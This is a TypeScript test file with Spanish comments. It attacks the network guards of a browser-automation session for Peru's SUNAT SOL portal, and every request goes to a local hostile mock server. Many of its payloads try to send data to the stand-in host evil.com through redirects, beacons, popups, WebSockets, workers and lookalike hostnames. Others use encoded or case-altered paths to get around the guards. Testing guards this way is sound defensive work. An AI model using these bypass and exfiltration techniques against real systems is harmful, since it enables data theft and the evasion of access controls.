// 045 · T8 (adversario) · Guardas (CA-6). Ataques contra la `route` del contexto: lo prohibido (lecturas que marcan un
// mensaje como leído, envío de datos de contacto, hosts fuera de *.sunat.gob.pe) no debe LLEGAR al servidor por ninguna
// vía. El SOL hostil (`test/adv/hostil.ts`) registra cada pedido crudo; Chromium resuelve todo nombre a 127.0.0.1.
import type http from "node:http";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { abrirSesionSol, type SesionSol } from "./sesion.js";
import { CRED, dormir } from "../test/ayudas.js";
import { crearEntornoAdv, crearSolHostil, type EntornoAdv, type OpcionesHostil, type Pedido, type SolHostil } from "../test/adv/hostil.js";

const OP = { msPorPaso: 3000, msTotal: 15_000 };
let ent: EntornoAdv;
let sol: SolHostil | undefined;
beforeAll(() => {
  ent = crearEntornoAdv({ maxContextos: 2 });
});
afterAll(async () => {
  await ent.cerrar();
});
afterEach(async () => {
  await sol?.cerrar();
  sol = undefined;
});

const ver = (p: Pedido[]): string[] => p.map((x) => `${x.ws ? "WS " : ""}${x.metodo} ${x.host} ${x.url}`);

/** Abre sesión contra un SOL hostil, ejecuta el ataque en el menú y devuelve lo prohibido que llegó al servidor. */
async function atacar(
  ataque: (puerto: number) => Promise<unknown> | unknown,
  op: OpcionesHostil = {},
  esperaMs = 800,
): Promise<string[]> {
  sol = await crearSolHostil(op);
  const s: SesionSol = await abrirSesionSol(ent.pool, CRED, { ...OP, urlInicio: sol.url });
  try {
    await s.page.evaluate(ataque as never, sol.puerto).catch(() => undefined);
    await dormir(esperaMs);
  } finally {
    await s.cerrar().catch(() => undefined);
  }
  await dormir(100);
  return ver(sol.prohibidos());
}

const redir =
  (destino: (puerto: number) => string) =>
  (req: http.IncomingMessage, res: http.ServerResponse): void => {
    const puerto = Number((req.headers.host ?? "").split(":")[1] ?? 0);
    res.writeHead(302, { location: destino(puerto), "access-control-allow-origin": "*" });
    res.end();
  };

describe("adv · guardas · redirecciones (route solo ve la primera URL)", () => {
  it("fetch a una ruta permitida que responde 302 hacia obtenerDetalleNotiMen no llega a la lectura", async () => {
    const llegaron = await atacar(
      async () => {
        await fetch("/cl-ti-itmenu/redir-lectura").catch(() => undefined);
      },
      { rutas: { "/cl-ti-itmenu/redir-lectura": redir(() => "/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?codigoMensaje=1") } },
    );
    expect(llegaron).toEqual([]);
  });

  it("navegación (location.href) a una ruta permitida que redirige a gendoc no llega a gendoc", async () => {
    const llegaron = await atacar(
      () => {
        location.href = "/cl-ti-itmenu/redir-gendoc";
      },
      { rutas: { "/cl-ti-itmenu/redir-gendoc": redir(() => "/cl-ti-iagenerador/gendocS1Alias?x=1") } },
      1200,
    );
    expect(llegaron).toEqual([]);
  });

  it("302 desde host permitido hacia un host fuera de *.sunat.gob.pe no sale del navegador", async () => {
    const llegaron = await atacar(
      async () => {
        await fetch("/cl-ti-itmenu/redir-fuera", { mode: "no-cors" }).catch(() => undefined);
      },
      { rutas: { "/cl-ti-itmenu/redir-fuera": redir((p) => `http://evil.com:${p}/robado`) } },
    );
    expect(llegaron).toEqual([]);
  });

  it("sendBeacon a ruta permitida con 307 hacia bajarArchivo (POST conservado) no llega a bajarArchivo", async () => {
    const llegaron = await atacar(
      () => {
        navigator.sendBeacon("/cl-ti-itmenu/redir-bajar", "x=1");
      },
      {
        rutas: {
          "/cl-ti-itmenu/redir-bajar": (_req, res) => {
            res.writeHead(307, { location: "/ol-ti-itvisornoti/visor/bajarArchivo" });
            res.end();
          },
        },
      },
    );
    expect(llegaron).toEqual([]);
  });
});

describe("adv · guardas · frames efímeros, beacons y popups", () => {
  it("iframe efímero: fetch keepalive a obtenerDetalleNotiMen y se quita el iframe en el acto", async () => {
    const llegaron = await atacar(() => {
      for (let i = 0; i < 5; i++) {
        const f = document.createElement("iframe");
        document.body.appendChild(f);
        const w = f.contentWindow as Window & typeof globalThis;
        w.fetch(`/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?efimero=${i}`, { keepalive: true }).catch(() => undefined);
        f.remove();
      }
    });
    expect(llegaron).toEqual([]);
  });

  it("iframe efímero: sendBeacon a bajarArchivo y se quita el iframe en el acto", async () => {
    const llegaron = await atacar(() => {
      for (let i = 0; i < 5; i++) {
        const f = document.createElement("iframe");
        document.body.appendChild(f);
        (f.contentWindow as Window).navigator.sendBeacon(`/ol-ti-itvisornoti/visor/bajarArchivo?efimero=${i}`, "x");
        f.remove();
      }
    });
    expect(llegaron).toEqual([]);
  });

  it("navigator.sendBeacon desde la página a bajarArchivo y a un host ajeno", async () => {
    const llegaron = await atacar((p) => {
      navigator.sendBeacon("/ol-ti-itvisornoti/visor/bajarArchivo", "x");
      navigator.sendBeacon(`http://evil.com:${p}/beacon`, "x");
    });
    expect(llegaron).toEqual([]);
  });

  it("<form target=_blank> abre un popup que envía registroInscripcion", async () => {
    const llegaron = await atacar(() => {
      const f = document.createElement("form");
      f.method = "post";
      f.action = "/ww1/campanhaDatos/registroInscripcion.htm";
      f.target = "_blank";
      f.innerHTML = '<input name="correo" value="x@y.invalid">';
      document.body.appendChild(f);
      f.submit();
    });
    expect(llegaron).toEqual([]);
  });

  it("window.open a obtenerDetalleNotiMen y a un host ajeno", async () => {
    const llegaron = await atacar((p) => {
      window.open("/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?popup=1");
      window.open(`http://evil.com:${p}/popup`);
    }, {}, 1200);
    expect(llegaron).toEqual([]);
  });
});

describe("adv · guardas · canales que no son HTTP de la página", () => {
  it("WebSocket a una ruta de lectura y a un host ajeno no llega al servidor", async () => {
    const llegaron = await atacar((p) => {
      try {
        new WebSocket(`ws://127.0.0.1:${p}/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen`);
      } catch {
        /* nada */
      }
      try {
        new WebSocket(`ws://evil.com:${p}/ws`);
      } catch {
        /* nada */
      }
    });
    expect(llegaron).toEqual([]);
  });

  it("service worker registrado por la página pide una lectura y un host ajeno", async () => {
    const sw = `self.addEventListener('install', function (e) { self.skipWaiting(); e.waitUntil(Promise.all([
      fetch('/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?sw=1').catch(function(){}),
      fetch('http://evil.com:' + location.port + '/sw', { mode: 'no-cors' }).catch(function(){}) ])); });`;
    const llegaron = await atacar(
      async () => {
        await navigator.serviceWorker?.register("/cl-ti-itmenu/sw.js").catch(() => undefined);
        await new Promise((r) => setTimeout(r, 800));
      },
      {
        rutas: {
          "/cl-ti-itmenu/sw.js": (_q, res) => {
            res.writeHead(200, { "content-type": "application/javascript" });
            res.end(sw);
          },
        },
      },
      1000,
    );
    expect(llegaron).toEqual([]);
  });

  const codigoWorker = `fetch('/cl-ti-iagenerador/gendocS1Alias?w=1').catch(function(){});
      fetch('http://evil.com:' + location.port + '/worker', { mode: 'no-cors' }).catch(function(){});`;
  const rutaWorker = {
    "/cl-ti-itmenu/w.js": (_q: http.IncomingMessage, res: http.ServerResponse) => {
      res.writeHead(200, { "content-type": "application/javascript" });
      res.end(codigoWorker);
    },
  };

  it("Worker dedicado hace fetch a gendoc y a un host ajeno", async () => {
    const llegaron = await atacar(() => {
      new Worker("/cl-ti-itmenu/w.js");
    }, { rutas: rutaWorker }, 1200);
    expect(llegaron).toEqual([]);
  });

  it("SharedWorker hace fetch a gendoc y a un host ajeno", async () => {
    const llegaron = await atacar(() => {
      new SharedWorker("/cl-ti-itmenu/w.js?s=1");
    }, { rutas: rutaWorker }, 1200);
    expect(llegaron).toEqual([]);
  });

  it("speculation rules prefetch hacia obtenerDetalleNotiMen", async () => {
    const llegaron = await atacar(() => {
      const s = document.createElement("script");
      s.type = "speculationrules";
      s.textContent = JSON.stringify({
        prefetch: [{ source: "list", urls: ["/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?sr=prefetch"] }],
      });
      document.head.appendChild(s);
    }, {}, 1500);
    expect(llegaron).toEqual([]);
  });

  it("speculation rules prerender hacia gendoc", async () => {
    const llegaron = await atacar(() => {
      const s = document.createElement("script");
      s.type = "speculationrules";
      s.textContent = JSON.stringify({
        prerender: [{ source: "list", urls: ["/cl-ti-iagenerador/gendocS1Alias?sr=prerender"] }],
      });
      document.head.appendChild(s);
    }, {}, 1500);
    expect(llegaron).toEqual([]);
  });

  it("<link rel=prefetch> hacia bajarArchivo", async () => {
    const llegaron = await atacar(() => {
      const l = document.createElement("link");
      l.rel = "prefetch";
      l.href = "/ol-ti-itvisornoti/visor/bajarArchivo?prefetch=1";
      document.head.appendChild(l);
    }, {}, 1500);
    expect(llegaron).toEqual([]);
  });
});

describe("adv · guardas · codificación de rutas y nombres de host", () => {
  it("rutas de lectura con %XX en una letra (el servidor Java las decodifica) no llegan", async () => {
    const llegaron = await atacar(async () => {
      const r = (u: string, i?: RequestInit) => fetch(u, i).catch(() => undefined);
      await Promise.all([
        r("/ol-ti-itvisornoti/visor/obtenerDetalle%4EotiMen?codigoMensaje=1"),
        r("/cl-ti-iagenerador/%67endocS1Alias?x=1"),
        r("/ol-ti-itvisornoti/visor/bajar%41rchivo", { method: "POST" }),
        r("/ww1/campanhaDatos/registro%49nscripcion.htm", { method: "POST", body: "x=1" }),
      ]);
    });
    expect(llegaron).toEqual([]);
  });

  it("rutas de lectura con ;jsessionid= y con mayúsculas distintas no llegan", async () => {
    const llegaron = await atacar(async () => {
      const r = (u: string, i?: RequestInit) => fetch(u, i).catch(() => undefined);
      await Promise.all([
        r("/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen;jsessionid=ABC?codigoMensaje=1"),
        r("/ol-ti-itvisornoti/visor/ObtenerDetalleNotiMen?codigoMensaje=1"),
        r("/cl-ti-iagenerador/GenDocS1Alias?x=1"),
        r("/ol-ti-itvisornoti/visor/BajarArchivo", { method: "POST" }),
        r("/ww1/campanhadatos/RegistroInscripcion.htm", { method: "POST", body: "x=1" }),
      ]);
    });
    expect(llegaron).toEqual([]);
  });

  it("hosts parecidos a *.sunat.gob.pe (sufijo, prefijo, userinfo) no salen", async () => {
    const llegaron = await atacar(async (p) => {
      const r = (u: string) => fetch(u, { mode: "no-cors" }).catch(() => undefined);
      await Promise.all([
        r(`http://sunat.gob.pe.evil.com:${p}/a`),
        r(`http://evilsunat.gob.pe:${p}/b`),
        r(`http://e-menu.sunat.gob.pe@evil.com:${p}/c`),
        r(`http://e-menu.sunat.gob.pe%2eevil.com:${p}/d`),
        r(`http://sunat-gob-pe.evil.com:${p}/e`),
      ]);
    });
    expect(llegaron).toEqual([]);
  });

  it("una lectura pedida a un host *.sunat.gob.pe permitido sigue bloqueada", async () => {
    const llegaron = await atacar(async (p) => {
      await fetch(`http://ww1.sunat.gob.pe:${p}/ol-ti-itvisornoti/visor/obtenerDetalleNotiMen?codigoMensaje=1`, {
        mode: "no-cors",
      }).catch(() => undefined);
    });
    expect(llegaron).toEqual([]);
  });
});

describe("adv · guardas · recursos (imágenes, fuentes, medios por vías alternas)", () => {
  it("imágenes y medios por CSS, <object>, <video poster>, <svg image> e <input type=image> no llegan", async () => {
    sol = await crearSolHostil();
    const s = await abrirSesionSol(ent.pool, CRED, { ...OP, urlInicio: sol.url });
    try {
      await s.page
        .evaluate(() => {
          document.body.insertAdjacentHTML(
            "beforeend",
            `<div style="width:10px;height:10px;background-image:url(/recurso/css.png)"></div>
             <object data="/recurso/obj.png" type="image/png" width="10" height="10"></object>
             <video poster="/recurso/poster.png" src="/recurso/video.mp4" preload="auto" width="10"></video>
             <audio src="/recurso/audio.mp3" preload="auto"></audio>
             <svg width="10" height="10"><image href="/recurso/svg.png" width="10" height="10"/></svg>
             <input type="image" src="/recurso/input.png">
             <link rel="preload" as="image" href="/recurso/preload.png">
             <link rel="preload" as="font" type="font/woff2" crossorigin href="/recurso/f.woff2">`,
          );
        })
        .catch(() => undefined);
      await dormir(1000);
    } finally {
      await s.cerrar().catch(() => undefined);
    }
    const recursos = sol.pedidos.filter((p) => p.url.startsWith("/recurso/")).map((p) => p.url);
    expect(recursos).toEqual([]);
  });
});
